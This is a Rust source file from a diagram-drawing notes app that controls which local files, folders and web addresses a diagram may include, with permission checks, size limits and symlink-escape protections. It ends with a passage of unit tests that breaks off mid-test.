//! Files and addresses that a diagram includes: what may be read, what has to be asked for, and what the engine gets.
//!
//! The program that draws sees neither the disk nor the network. All that can be read in the text is found here before
//! it is asked to draw (include_scan.rs); what it asks for after that is either a local file or a mistake. An address is
//! never taken from it once it has seen a file.
//!
//! Nothing here runs on the main thread.

use crate::address::{has_scheme, is_c4, Address};
use crate::diagram_wire::{Language, Link, LARGEST_FILE, LARGEST_FILES, MOST_FILES, MOST_LINKS};
use crate::files::{self, Found};
use crate::include_scan::{scan, scan_all, words, Scan};
use crate::structurizr_lines::DEEPEST_INCLUDE;
use crate::structurizr_scan;
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet, VecDeque};
use std::ffi::{c_char, c_int, OsStr};
use std::fs::File;
use std::hash::{Hash, Hasher};
use std::io::Read as _;
use std::os::fd::AsRawFd;
use std::os::unix::ffi::OsStrExt;
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Component, Path, PathBuf};
use std::sync::Arc;

/// Other names of libraries: `link` in `README.md` of their folders, in the same commit.
const OTHER_NAMES: [(&str, &str); 5] = [
    ("awslib", "awslib14"),
    ("bootstrap", "bootstrap1.13.1"),
    ("material", "material2.1.19"),
    ("material2", "material2.1.19"),
    ("material7", "material7.4.47"),
];
/// From one address to another.
const REDIRECTS: usize = 10;
/// Of a folder that is included as a whole: how deep its folders go, and how many files and folders are looked at.
const DEEPEST_FOLDER: usize = 16;
const MOST_ENTRIES: usize = 1000;
/// Libraries of PlantUML, as it has them on the day of the copy of C4 (scripts/vendor-plantuml.sh).
const LIBRARY: &str =
    "https://raw.githubusercontent.com/plantuml/plantuml-stdlib/d815e97de48b953b04d9419da344b3e0a5abf2df/stdlib";

/// What has come from an address.
#[derive(Debug, Clone, PartialEq)]
pub enum Page {
    Text(Arc<str>),
    /// An icon as it has come: only the program that decodes images reads it.
    Icon(Arc<[u8]>),
    /// The server names another address. The user is asked about it too.
    Moved(Address),
    TooLarge,
    Failed,
}

/// What a tab lets its diagrams include. It changes with every permission, and when files are to be read again.
#[derive(Debug, Clone, Default)]
pub struct Access {
    /// Together they tell one state from all others.
    pub tab: u64,
    pub epoch: u64,
    /// Of the document. `None`: it is not saved.
    pub folder: Option<PathBuf>,
    /// Where relative paths of the diagram start, if not in `folder`: the folder of the file of a picture. What may be
    /// read without asking stays the same.
    pub base: Option<PathBuf>,
    /// Files outside of the folder: their real paths.
    pub files: BTreeSet<PathBuf>,
    /// The same for folders.
    pub folders: BTreeSet<PathBuf>,
    pub pages: BTreeMap<Address, Page>,
    /// The same for icons: nothing that has been loaded as one is ever read as a text.
    pub icons: BTreeMap<Address, Page>,
}

impl Access {
    /// May this file or folder be read, by its real path?
    pub fn allows(&self, real: &Path) -> bool {
        // What is hidden in a folder is not included with it.
        let is_seen = |rest: &Path| !rest.components().any(|c| is_hidden(c.as_os_str()));
        self.folder.as_deref().and_then(real_path).is_some_and(|f| real.starts_with(f))
            || self.files.contains(real)
            || self.folders.iter().any(|f| real.strip_prefix(f).is_ok_and(is_seen))
    }
}

impl PartialEq for Access {
    fn eq(&self, other: &Access) -> bool {
        (self.tab, self.epoch, &self.base) == (other.tab, other.epoch, &other.base)
    }
}

impl Eq for Access {}

impl Hash for Access {
    fn hash<H: Hasher>(&self, to: &mut H) {
        (self.tab, self.epoch, &self.base).hash(to);
    }
}

/// What the user has to allow first.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Needs {
    pub files: BTreeSet<PathBuf>,
    pub folders: BTreeSet<PathBuf>,
    pub addresses: BTreeSet<Address>,
    /// Icons that the diagram names itself.
    pub icons: BTreeSet<Address>,
    /// Icons that a theme names: its author has chosen the addresses. So they are asked about apart.
    pub of_themes: BTreeSet<Address>,
    /// The file is the picture itself, not one that a diagram includes.
    pub picture: bool,
}

impl Needs {
    pub fn is_empty(&self) -> bool {
        *self == Needs { picture: self.picture, ..Needs::default() }
    }

    pub fn add(&mut self, more: Needs) {
        self.files.extend(more.files);
        self.folders.extend(more.folders);
        self.addresses.extend(more.addresses);
        self.icons.extend(more.icons);
        self.of_themes.extend(more.of_themes);
    }
}

/// What a picture is drawn without: themes and icons (styling.rs).
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Lacks {
    pub needs: Needs,
    pub problems: Vec<Problem>,
}

/// Why something is not included, with its name.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Problem {
    Needs(Box<Needs>),
    /// A relative path in a tab without a file.
    NotSaved,
    NoFile(String),
    /// A folder, a pipe, a device.
    NotAFile(String),
    /// macOS does not let znotes read it.
    Closed(String),
    TooLarge(String),
    /// Too many files, or too much text in them; this is the first that is too much.
    TooMuch(String),
    /// Not `https`, or not a name of a server.
    BadAddress(String),
    /// The engine has put it together after it had seen a file.
    BuiltAddress(String),
    /// A path that is not in the text, when something of the web is in the diagram.
    BuiltPath(String),
    NotLoaded(String),
    /// It includes itself.
    Circle(String),
    /// A folder with the file in it that includes the folder.
    OwnFolder(String),
    /// In a folder: a link to a folder, or to a file that is not in it.
    LinkInFolder(String),
    /// It goes too deep, or has too much in it.
    LargeFolder(String),
    /// A file from the web names one of the disk.
    DiskFromWeb(String),
    /// It is no picture, or not one that znotes reads.
    BadIcon(String),
    /// The program asks for what it has.
    Nonsense,
}

impl Problem {
    /// About something in a folder, with a name that starts at the folder: with the one that starts as the folder is
    /// written in this line.
    fn in_folder(self, written: &str) -> Problem {
        let whole = |name: String| match name.is_empty() {
            true => written.to_string(),
            false => written.trim_end_matches('/').to_string() + &name,
        };
        match self {
            Problem::NoFile(name) => Problem::NoFile(whole(name)),
            Problem::NotAFile(name) => Problem::NotAFile(whole(name)),
            Problem::Closed(name) => Problem::Closed(whole(name)),
            Problem::TooLarge(name) => Problem::TooLarge(whole(name)),
            Problem::TooMuch(name) => Problem::TooMuch(whole(name)),
            Problem::LinkInFolder(name) => Problem::LinkInFolder(whole(name)),
            Problem::LargeFolder(name) => Problem::LargeFolder(whole(name)),
            other => other,
        }
    }
}

/// Where paths of a text start.
#[derive(Debug, Clone)]
pub enum Base {
    Folder(PathBuf),
    Web(Address),
    Nowhere,
}

struct Item {
    /// Of the file, for the user.
    name: String,
    text: Arc<str>,
    base: Base,
    /// Where a file is. A name in `base` may be a link to it.
    real: Option<PathBuf>,
    /// How many files include each other up to this one.
    depth: usize,
}

/// How much there is of files, or of pages.
#[derive(Debug, Clone, Copy, Default)]
struct Count {
    items: usize,
    size: usize,
    links: usize,
}

impl Count {
    fn is_too_much(&self) -> bool {
        self.items > MOST_FILES || self.size > LARGEST_FILES || self.links > MOST_LINKS
    }
}

/// What the engine is given.
pub struct Included {
    language: Language,
    access: Arc<Access>,
    items: Vec<Item>,
    /// Apart, so that no file changes which addresses are offered.
    of_files: Count,
    of_pages: Count,
    /// By real path, by address.
    files: BTreeMap<PathBuf, u32>,
    pages: BTreeMap<Address, u32>,
    links: BTreeMap<(u32, String), u32>,
    folders: BTreeMap<(u32, String), Vec<u32>>,
    /// Folders that have been read, by real path: one has many names, and an error in it is found only by reading. Names
    /// in errors start at the folder.
    read: HashMap<PathBuf, Result<Vec<u32>, Problem>>,
    /// What a workspace of Structurizr extends: files, never folders.
    bases: HashSet<(u32, String)>,
    /// All that is written in the texts, also what cannot be included.
    written: HashSet<(u32, String)>,
}

pub enum Target {
    /// znotes has it.
    Own,
    File(PathBuf),
    Web(Address),
}

impl Included {
    /// Everything that can be read in the text of a diagram and in the files it names. `built`: addresses the engine has
    /// put together from the same text alone.
    pub fn find(text: &str, language: Language, built: &[String], access: Arc<Access>) -> Result<Included, Problem> {
        let mut it = Included {
            language,
            access,
            items: Vec::new(),
            of_files: Count::default(),
            of_pages: Count::default(),
            files: BTreeMap::new(),
            pages: BTreeMap::new(),
            links: BTreeMap::new(),
            folders: BTreeMap::new(),
            read: HashMap::new(),
            bases: HashSet::new(),
            written: HashSet::new(),
        };
        // What is not there yet, and where it is named.
        let mut waiting: Vec<(u32, String, Needs)> = Vec::new();
        let its = it.scan(text, scan_all);
        // A variable that is still there gets its value from some file.
        // A library is there with small letters; as it is written, it comes below.
        let is_written = |b: &str| its.paths.iter().any(|p| is_same_library(p, b));
        for path in built.iter().filter(|b| !b.contains('$') && !is_written(b)) {
            let address = library(path).or_else(|| Address::built(path)).filter(|a| !is_c4(a.as_str()));
            if let Some(Err(Problem::Needs(n))) = address.map(|a| it.page(a, 0)) {
                waiting.push((0, path.clone(), *n));
            }
        }
        let mut names = vec![its.names];
        it.bases.extend(its.bases.into_iter().map(|p| (0, p)));
        let mut too_much = None;
        let mut queue: VecDeque<(u32, String)> = its.paths.into_iter().map(|p| (0, p)).collect();
        loop {
            let mut bases = Vec::new();
            // Those that have come since the last look.
            for item in &it.items[names.len() - 1..] {
                // The program does not go deeper.
                let is_deep = language == Language::Structurizr && item.depth >= DEEPEST_INCLUDE;
                let its = if is_deep { Scan::default() } else { it.scan(&item.text, scan) };
                let number = names.len() as u32;
                queue.extend(its.paths.into_iter().map(|p| (number, p)));
                bases.extend(its.bases.into_iter().map(|p| (number, p)));
                names.push(its.names);
            }
            it.bases.extend(bases);
            let Some((from, path)) = queue.pop_front() else { break };
            if !it.written.insert((from, path.clone())) {
                continue;
            }
            let target = it.target(from, &path);
            let is_file = matches!(target, Ok(Target::File(_)));
            if is_file && too_much.is_some() {
                continue;
            }
            match target.and_then(|t| it.include(from, &path, t)) {
                Err(Problem::Needs(n)) => waiting.push((from, path, *n)),
                // Addresses are looked for further: what is offered must not tell how many files there are.
                Err(e @ Problem::TooMuch(_)) if is_file => too_much = Some(e),
                Err(e @ Problem::TooMuch(_)) => return Err(e),
                // If there is something wrong with it, the engine may never come to this line. If it does, it asks.
                _ => {}
            }
        }
        let mut givers: HashMap<&str, Vec<usize>> = HashMap::new();
        for (i, words) in names.iter().enumerate() {
            words.iter().for_each(|w| givers.entry(w).or_default().push(i));
        }
        let mut needs = Needs::default();
        for (from, path, n) in waiting {
            // Such a word has another meaning when the engine comes to it: this is not the address it will ask for.
            let foreign =
                words(&path).any(|w| givers.get(w).is_some_and(|all| all.iter().any(|i| *i != from as usize)));
            if !foreign {
                needs.addresses.extend(n.addresses);
            }
            needs.files.extend(n.files);
            needs.folders.extend(n.folders);
        }
        // More could not be drawn anyway. Files are not counted before all addresses are there.
        if needs.addresses.len() > MOST_FILES {
            return Err(Problem::TooMuch(needs.addresses.last().map(Address::to_string).unwrap_or_default()));
        }
        if !needs.addresses.is_empty() {
            return Err(Problem::Needs(Box::new(needs)));
        }
        if let Some(problem) = too_much {
            return Err(problem);
        }
        it.check_all()?;
        if it.items.len() + needs.files.len() > MOST_FILES {
            return Err(Problem::TooMuch(needs.files.last().map(|f| f.display().to_string()).unwrap_or_default()));
        }
        if needs.files.is_empty() && needs.folders.is_empty() {
            Ok(it)
        } else {
            Err(Problem::Needs(Box::new(needs)))
        }
    }

    fn scan(&self, text: &str, plantuml: fn(&str) -> Scan) -> Scan {
        match self.language {
            Language::Structurizr => structurizr_scan::scan(text),
            _ => plantuml(text),
        }
    }

    /// Files and pages together.
    fn check_all(&self) -> Result<(), Problem> {
        let (a, b) = (self.of_files, self.of_pages);
        let all = Count { items: a.items + b.items, size: a.size + b.size, links: a.links + b.links };
        if all.is_too_much() {
            return Err(Problem::TooMuch(self.name(self.items.len() as u32)));
        }
        Ok(())
    }

    /// Is it a file that a page may want? The engine does not say whose procedure asks, so with a page in the diagram
    /// only files that are written in the texts of the user are given, and those that the block alone puts together.
    pub fn is_doubtful(&self, from: u32, path: &str) -> bool {
        self.of_pages.items > 0
            && !self.written.contains(&(from, path.to_string()))
            && matches!(self.target(from, path), Ok(Target::File(_)))
    }

    /// What the program asks for next is a workspace to extend.
    pub fn is_base(&mut self, from: u32, path: &str) {
        self.bases.insert((from, path.into()));
    }

    /// The engine asks for something that `find` has not given it. Only files are given: which address it asks for may
    /// depend on what it has read. `built`: as for `find`, needed for what `is_doubtful`.
    pub fn supply(&mut self, from: u32, path: &str, built: &[String]) -> Result<(), Problem> {
        let key = (from, path.to_string());
        // A folder may be known as one that is included.
        let is_known = self.links.contains_key(&key) || self.folders.contains_key(&key) && !self.bases.contains(&key);
        if from as usize > self.items.len() || is_known {
            return Err(Problem::Nonsense);
        }
        // The engine writes names of libraries with small letters, and addresses have others.
        let is_ours = self.language == Language::Structurizr;
        let mut all = self.written.iter().filter(|_| !is_ours);
        let same = all.find(|(_, p)| is_same_library(p, path)).map(|w| w.1.clone());
        let path = same.as_deref().unwrap_or(path);
        // Before the disk is touched.
        if self.is_doubtful(from, path) && !(from == 0 && built.iter().any(|b| b == path)) {
            return Err(Problem::BuiltPath(path.into()));
        }
        let target = self.target(from, path);
        if let (Ok(Target::Web(address)), true, false) = (&target, is_ours, self.written.contains(&key)) {
            // Also one that is loaded: it is not what the user has been shown for this line.
            return Err(Problem::BuiltAddress(address.to_string()));
        }
        match target.and_then(|t| self.include(from, path, t)) {
            Ok(true) => self.check_all(),
            Ok(false) => Err(Problem::Nonsense),
            Err(Problem::Needs(n)) if !n.addresses.is_empty() => {
                Err(Problem::BuiltAddress(n.addresses.first().map(Address::to_string).unwrap_or_default()))
            }
            Err(e) => Err(e),
        }
    }

    pub fn files(&self) -> Vec<Arc<str>> {
        self.items.iter().map(|i| i.text.clone()).collect()
    }

    pub fn links(&self) -> Vec<Link> {
        let link = |((from, path), to): (&(u32, String), &u32)| Link { from: *from, path: path.clone(), to: *to };
        let of_folders = self.folders.iter().flat_map(|(key, all)| all.iter().map(move |to| (key, to)));
        self.links.iter().chain(of_folders).map(link).collect()
    }

    /// Of a file, by its number.
    pub fn name(&self, number: u32) -> String {
        let item = (number as usize).checked_sub(1).and_then(|i| self.items.get(i));
        item.map(|i| i.name.clone()).unwrap_or_default()
    }

    /// `false`: the engine has it already.
    fn include(&mut self, from: u32, path: &str, target: Target) -> Result<bool, Problem> {
        let is_ours = self.language == Language::Structurizr;
        let depth = (from as usize).checked_sub(1).map_or(1, |i| self.items[i].depth + 1);
        let (to, count) = match target {
            Target::Own => return Ok(false),
            Target::File(folder) if is_ours && folder.is_dir() => {
                if self.bases.contains(&(from, path.to_string())) {
                    return Err(Problem::NotAFile(path.into()));
                }
                let all = self.whole_folder(from, &folder, path, depth)?;
                self.of_files.links += all.len();
                if self.of_files.is_too_much() {
                    return Err(Problem::TooMuch(path.into()));
                }
                self.folders.insert((from, path.to_string()), all);
                return Ok(true);
            }
            Target::Web(address) => (self.page(address, depth)?, &mut self.of_pages),
            Target::File(file) => (self.file(&file, path, depth)?, &mut self.of_files),
        };
        count.links += 1;
        if count.is_too_much() {
            return Err(Problem::TooMuch(path.into()));
        }
        // The engine does not say who asks for a file of a library.
        let from = if !is_ours && library(path).is_some() { 0 } else { from };
        self.links.insert((from, path.to_string()), to);
        Ok(true)
    }

    pub fn target(&self, from: u32, path: &str) -> Result<Target, Problem> {
        let is_ours = self.language == Language::Structurizr;
        if path.starts_with('<') && !is_ours {
            if path.to_ascii_lowercase().starts_with("<c4/") {
                return Ok(Target::Own);
            }
            return library(path).map(Target::Web).ok_or_else(|| Problem::NotLoaded(path.into()));
        }
        let bad = || Problem::BadAddress(path.into());
        if has_scheme(path) {
            if is_c4(path) && !is_ours {
                return Ok(Target::Own);
            }
            return Address::written(path).map(Target::Web).ok_or_else(bad);
        }
        let folder = Base::Folder(self.access.base.clone().or_else(|| self.access.folder.clone()).unwrap_or_default());
        let base = match (from as usize).checked_sub(1) {
            Some(i) => &self.items[i].base,
            None if self.access.folder.is_none() => &Base::Nowhere,
            None => &folder,
        };
        match base {
            Base::Nowhere => Err(Problem::NotSaved),
            // A file from the web gets nothing from the disk.
            Base::Web(_) if is_ours && path.starts_with(['/', '~']) => Err(Problem::DiskFromWeb(path.into())),
            Base::Web(address) => address.join(path).map(Target::Web).ok_or_else(bad),
            Base::Folder(folder) => Ok(Target::File(folder.join(path))),
        }
    }

    fn page(&mut self, address: Address, depth: usize) -> Result<u32, Problem> {
        let (address, text) = page(&self.access, address)?;
        if let Some(number) = self.pages.get(&address) {
            return Ok(*number);
        }
        let number = self.add(address.to_string(), text, Base::Web(address.clone()), None, depth)?;
        self.pages.insert(address, number);
        Ok(number)
    }

    /// The text of a file, by its number; 0 is not one of them.
    pub fn text(&self, number: u32) -> Option<Arc<str>> {
        self.items.get((number as usize).checked_sub(1)?).map(|i| i.text.clone())
    }

    pub fn access(&self) -> &Access {
        &self.access
    }

    /// All files of a folder and of those in it, by name. All of them or none.
    fn whole_folder(&mut self, from: u32, path: &Path, written: &str, depth: usize) -> Result<Vec<u32>, Problem> {
        let real = real_path(path).ok_or_else(|| Problem::Closed(written.into()))?;
        // It would include itself, and in the folder of the user's own things a look at everything makes macOS ask about
        // "Documents" and others. So this is before the look.
        let item = (from as usize).checked_sub(1).map(|i| &self.items[i]);
        let of_item = item.and_then(|i| if let Base::Folder(folder) = &i.base { Some(&**folder) } else { None });
        let mut homes: Vec<PathBuf> = [self.access.folder.as_deref(), self.access.base.as_deref(), of_item]
            .into_iter()
            .flatten()
            .filter_map(real_path)
            .collect();
        homes.extend(item.and_then(|i| i.real.clone()));
        if homes.iter().any(|h| h.starts_with(&real)) {
            return Err(Problem::OwnFolder(written.into()));
        }
        if !self.access.allows(&real) {
            return Err(Problem::Needs(Box::new(Needs { folders: [real].into(), ..Needs::default() })));
        }
        if let Some(known) = self.read.get(&real) {
            return known.clone().map_err(|e| e.in_folder(written));
        }
        let read = match walk(&real, "").and_then(|files| read_all(&real, &files, "")) {
            Ok(read) => read,
            Err(e) => {
                self.read.insert(real, Err(e.clone()));
                return Err(e.in_folder(written));
            }
        };
        let mut all = Vec::new();
        if read.is_empty() {
            all.push(self.add(written.into(), "".into(), Base::Folder(real.clone()), Some(real.clone()), depth)?);
        }
        let folder = real;
        for Read { path, real, text } in read {
            let number = match self.files.get(&real) {
                Some(number) => *number,
                None => {
                    let name = name_in(&folder, &path, written);
                    let base = Base::Folder(path.parent().unwrap_or(Path::new("/")).to_path_buf());
                    let number = self.add(name, text, base, Some(real.clone()), depth)?;
                    self.files.insert(real, number);
                    number
                }
            };
            all.push(number);
        }
        self.read.insert(folder, Ok(all.clone()));
        Ok(all)
    }

    fn file(&mut self, path: &Path, written: &str, depth: usize) -> Result<u32, Problem> {
        let (file, real) = allowed(&self.access, path, written)?;
        if let Some(number) = self.files.get(&real) {
            return Ok(*number);
        }
        let text = whole(file, written)?;
        let folder = path.parent().unwrap_or(Path::new("/")).to_path_buf();
        let number = self.add(written.into(), text, Base::Folder(folder), Some(real.clone()), depth)?;
        self.files.insert(real, number);
        Ok(number)
    }

    fn add(
        &mut self,
        name: String,
        text: Arc<str>,
        base: Base,
        real: Option<PathBuf>,
        depth: usize,
    ) -> Result<u32, Problem> {
        let count = if matches!(base, Base::Web(_)) { &mut self.of_pages } else { &mut self.of_files };
        let more = Count { items: count.items + 1, size: count.size + text.len(), ..*count };
        if more.is_too_much() {
            return Err(Problem::TooMuch(name));
        }
        *count = more;
        self.items.push(Item { name, text, base, real, depth });
        Ok(self.items.len() as u32)
    }
}

/// Where an address leads by what has been loaded, and what is there. The last address may be one to ask about.
fn follow(pages: &BTreeMap<Address, Page>, mut address: Address) -> (Address, Option<&Page>) {
    for _ in 0..=REDIRECTS {
        match pages.get(&address) {
            Some(Page::Moved(to)) => address = to.clone(),
            other => return (address, other),
        }
    }
    (address, Some(&Page::Failed))
}

/// A text from the web, with the address it has come from at last.
pub fn page(access: &Access, address: Address) -> Result<(Address, Arc<str>), Problem> {
    match follow(&access.pages, address) {
        (address, None) => Err(Problem::Needs(Box::new(Needs { addresses: [address].into(), ..Needs::default() }))),
        (address, Some(Page::Text(text))) => Ok((address, text.clone())),
        (address, Some(Page::TooLarge)) => Err(Problem::TooLarge(address.to_string())),
        (address, Some(_)) => Err(Problem::NotLoaded(address.to_string())),
    }
}

/// The same for an icon. The first one is an address to ask about.
pub fn icon_page(access: &Access, address: Address) -> Result<Arc<[u8]>, Result<Address, Problem>> {
    match follow(&access.icons, address) {
        (address, None) => Err(Ok(address)),
        (_, Some(Page::Icon(data))) => Ok(data.clone()),
        (address, Some(Page::TooLarge)) => Err(Err(Problem::TooLarge(address.to_string()))),
        (address, Some(_)) => Err(Err(Problem::NotLoaded(address.to_string()))),
    }
}

/// `<tupadr3/common>` is a file of the library of PlantUML. znotes has only C4 of it.
fn library(path: &str) -> Option<Address> {
    let inside = path.strip_prefix('<')?.strip_suffix('>')?;
    let (library, file) = inside.split_once('/')?;
    let good = |c: char| c.is_ascii_alphanumeric() || "._-/".contains(c);
    if library.eq_ignore_ascii_case("c4") || !inside.chars().all(good) || inside.contains("..") {
        return None;
    }
    let file = file.strip_suffix(".puml").unwrap_or(file);
    let library = OTHER_NAMES.iter().find(|n| n.0.eq_ignore_ascii_case(library)).map_or(library, |n| n.1);
    Address::built(&format!("{LIBRARY}/{library}/{file}.puml"))
}

/// As the engine sees it.
fn is_same_library(a: &str, b: &str) -> bool {
    let name = |p: &str| {
        let inside = p.strip_prefix('<')?.strip_suffix('>')?.to_ascii_lowercase();
        Some(inside.strip_suffix(".puml").map(str::to_string).unwrap_or(inside))
    };
    name(a).is_some_and(|a| Some(a) == name(b))
}

/// The file of a diagram that stands in a document as a picture, by the rules of files that are included: one of the
/// folder of the document is read at once, any other one when the user has allowed it. With its text comes its folder.
pub fn picture(path: &str, access: &Access) -> Result<(Arc<str>, PathBuf), Problem> {
    let found = match files::find(path, access.folder.as_deref()) {
        Found::File(found) => found,
        Found::Missing => return Err(Problem::NoFile(path.into())),
        Found::NoFolder => return Err(Problem::NotSaved),
    };
    let (file, real) = open(&found, path)?;
    let inside = access.folder.as_deref().and_then(real_path).is_some_and(|f| real.starts_with(f));
    if !inside && !access.files.contains(&real) {
        return Err(Problem::Needs(Box::new(Needs { files: [real].into(), picture: true, ..Needs::default() })));
    }
    Ok((whole(file, path)?, found.parent().unwrap_or(Path::new("/")).to_path_buf()))
}

/// A file that may be read, open, and where it really is. It is asked every time: another file may be there by now.
pub fn allowed(access: &Access, path: &Path, written: &str) -> Result<(File, PathBuf), Problem> {
    let (file, real) = open(path, written)?;
    if !access.allows(&real) {
        return Err(Problem::Needs(Box::new(Needs { files: [real].into(), ..Needs::default() })));
    }
    Ok((file, real))
}

pub fn whole(file: File, written: &str) -> Result<Arc<str>, Problem> {
    text(&bytes(file, written)?).ok_or_else(|| Problem::TooLarge(written.into()))
}

/// Of a file, and not one more than `LARGEST_FILE` and one.
pub fn bytes(file: File, written: &str) -> Result<Vec<u8>, Problem> {
    let mut bytes = Vec::new();
    file.take(LARGEST_FILE as u64 + 1).read_to_end(&mut bytes).map_err(|_| Problem::Closed(written.into()))?;
    Ok(bytes)
}

/// `None`: it is too long.
pub fn text(bytes: &[u8]) -> Option<Arc<str>> {
    let bytes = bytes.strip_prefix(b"\xef\xbb\xbf").unwrap_or(bytes);
    let text = (bytes.len() <= LARGEST_FILE).then(|| String::from_utf8_lossy(bytes))?;
    // A wrong byte becomes three.
    (text.len() <= LARGEST_FILE).then(|| text.into())
}

// ---- Files ---------------------------------------------------------------------------------------------------

const O_NONBLOCK: c_int = 4;
const O_NOCTTY: c_int = 0x20000;
const F_GETPATH: c_int = 50;
const MAXPATHLEN: usize = 1024;

extern "C" {
    fn fcntl(fd: c_int, command: c_int, ...) -> c_int;
}

/// Where an open file really is.
fn path_of(file: &File) -> Option<PathBuf> {
    let mut path = [0u8; MAXPATHLEN];
    // SAFETY: the buffer has the size that macOS asks for.
    let good = unsafe { fcntl(file.as_raw_fd(), F_GETPATH, path.as_mut_ptr().cast::<c_char>()) } == 0;
    let length = path.iter().position(|b| *b == 0)?;
    (good && length > 0).then(|| PathBuf::from(OsStr::from_bytes(&path[..length])))
}

fn real_path(folder: &Path) -> Option<PathBuf> {
    File::open(folder).ok().and_then(|f| path_of(&f))
}

/// An ordinary file, opened once: what it is and where it is are asked of the open file. A pipe does not hold the
/// thread, and a number of a file that znotes has open (`/dev/fd/3`) is not a name of a file.
fn open(path: &Path, written: &str) -> Result<(File, PathBuf), Problem> {
    let missing = |e: std::io::Error| match e.kind() {
        std::io::ErrorKind::PermissionDenied => Problem::Closed(written.into()),
        _ => Problem::NoFile(written.into()),
    };
    let not_a_file = || Problem::NotAFile(written.into());
    let plain = path.canonicalize().map_err(missing)?;
    if plain.starts_with("/dev") || path.components().any(|c| matches!(c, Component::Normal(n) if n == "..namedfork")) {
        return Err(not_a_file());
    }
    // Opening a device may do something by itself.
    if !std::fs::metadata(&plain).map_err(missing)?.is_file() {
        return Err(not_a_file());
    }
    let file = File::options().read(true).custom_flags(O_NONBLOCK | O_NOCTTY).open(path).map_err(missing)?;
    if !file.metadata().map_err(missing)?.is_file() {
        return Err(not_a_file());
    }
    let real = path_of(&file).ok_or_else(not_a_file)?;
    Ok((file, real))
}

fn is_hidden(name: &OsStr) -> bool {
    name.as_bytes().starts_with(b".")
}

/// Of a file in a folder that is included, for the user.
fn name_in(folder: &Path, path: &Path, written: &str) -> String {
    let rest = path.strip_prefix(folder).unwrap_or(path);
    format!("{}/{}", written.trim_end_matches('/'), rest.display())
}

/// Files of a folder and of those in it, by name, without hidden ones. Nothing is opened, and no link to a folder is
/// followed.
fn walk(folder: &Path, written: &str) -> Result<Vec<PathBuf>, Problem> {
    let name = |path: &Path| name_in(folder, path, written);
    let mut files = Vec::new();
    let mut looked = 0;
    // The next one at the end. The depth is that of a folder; files have none.
    let mut next = vec![(folder.to_path_buf(), Some(0))];
    while let Some((path, depth)) = next.pop() {
        let Some(depth) = depth else {
            if files.len() >= MOST_FILES {
                return Err(Problem::TooMuch(name(&path)));
            }
            files.push(path);
            continue;
        };
        if depth > DEEPEST_FOLDER {
            return Err(Problem::LargeFolder(name(&path)));
        }
        let closed = |_| Problem::Closed(name(&path));
        let mut inside = Vec::new();
        for entry in std::fs::read_dir(&path).map_err(closed)? {
            let entry = entry.map_err(closed)?;
            looked += 1;
            if looked > MOST_ENTRIES {
                return Err(Problem::LargeFolder(written.into()));
            }
            if is_hidden(&entry.file_name()) {
                continue;
            }
            let (path, kind) = (entry.path(), entry.file_type().map_err(closed)?);
            if kind.is_symlink() && path.is_dir() {
                return Err(Problem::LinkInFolder(name(&path)));
            }
            inside.push((path, kind.is_dir().then_some(depth + 1)));
        }
        inside.sort_unstable_by(|a, b| b.0.cmp(&a.0));
        next.append(&mut inside);
    }
    Ok(files)
}

/// A file of a folder.
struct Read {
    path: PathBuf,
    real: PathBuf,
    text: Arc<str>,
}

/// Another file may be in the place of one that `walk` has seen: where it is, the open file says.
fn read_all(folder: &Path, files: &[PathBuf], written: &str) -> Result<Vec<Read>, Problem> {
    let mut size = 0;
    let read = files.iter().map(|path| {
        let name = name_in(folder, path, written);
        let (file, real) = open(path, &name)?;
        if !real.starts_with(folder) {
            return Err(Problem::LinkInFolder(name));
        }
        let text = whole(file, &name)?;
        size += text.len();
        if size > LARGEST_FILES {
            return Err(Problem::TooMuch(name));
        }
        Ok(Read { path: path.clone(), real, text })
    });
    read.collect()
}

/// A path or an address for the user: signs that cannot be seen, or turn the text around, are shown by their codes.
pub fn visible(text: &str) -> String {
    let hidden = |c: char| {
        c.is_control()
            || matches!(c, '\u{ad}' | '\u{61c}' | '\u{180e}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}'
                | '\u{2060}'..='\u{206f}' | '\u{feff}' | '\u{fff9}'..='\u{fffb}' | '\u{e0000}'..='\u{e007f}')
    };
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        if hidden(c) {
            out += &format!("\\u{{{:x}}}", c as u32);
        } else {
            out.push(c);
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::files::tests::Folder;
    use std::os::unix::fs::symlink;

    fn write(root: &Folder, name: &str, text: &str) -> PathBuf {
        let path = root.file(name);
        std::fs::write(&path, text).unwrap();
        real_path(&path).unwrap()
    }

    fn access(root: &Folder) -> Access {
        Access { folder: Some(root.0.join("doc")), ..Access::default() }
    }

    fn find(text: &str, access: &Access) -> Result<Included, Problem> {
        Included::find(text, Language::PlantUml, &[], Arc::new(access.clone()))
    }

    fn needs(text: &str, access: &Access) -> (Vec<String>, Vec<String>) {
        match find(text, access) {
            Err(Problem::Needs(n)) => {
                let files = n.files.iter().map(|f| f.file_name().unwrap().to_str().unwrap().into()).collect();
                (files, n.addresses.iter().map(Address::to_string).collect())
            }
            Err(e) => panic!("{text}: {e:?}"),
            Ok(_) => Default::default(),
        }
    }

    fn page(access: &mut Access, address: &str, page: Page) {
        access.pages.insert(Address::written(address).unwrap(), page);
    }

    fn given(it: &Included, from: u32, path: &str) -> Option<String> {
        let to = it.links.get(&(from, path.to_string()))?;
        Some(it.items[*to as usize - 1].text.to_string())
    }

    /// AC-D7 and all other ways out of the folder.
    #[test]
    fn files_of_the_folder_and_others() {
        let root = Folder::new("include-files");
        write(&root, "doc/a.puml", "!include sub/b.puml\nclass A");
        write(&root, "doc/sub/b.puml", "!include c.puml\n!include ../a.puml\nclass B");
        write(&root, "doc/sub/c.puml", "class C");
        let secret = write(&root, "secret.txt", "key");
        write(&root, "doc-secret/x.puml", "near");
        symlink("../secret.txt", root.0.join("doc/out.puml")).unwrap();
        symlink("..", root.0.join("doc/up")).unwrap();
        symlink("sub/c.puml", root.0.join("doc/in.puml")).unwrap();
        let mut access = access(&root);
        let it = find("!include a.puml\n!include in.puml", &access).unwrap();
        assert_eq!(it.items.len(), 3, "c.puml is there once");
        let b = it.links[&(1, "sub/b.puml".into())];
        assert_eq!(given(&it, b, "c.puml").as_deref(), Some("class C"));
        assert_eq!(it.links[&(b, "../a.puml".into())], 1);

        let absolute = secret.to_str().unwrap().to_string();
        for path in
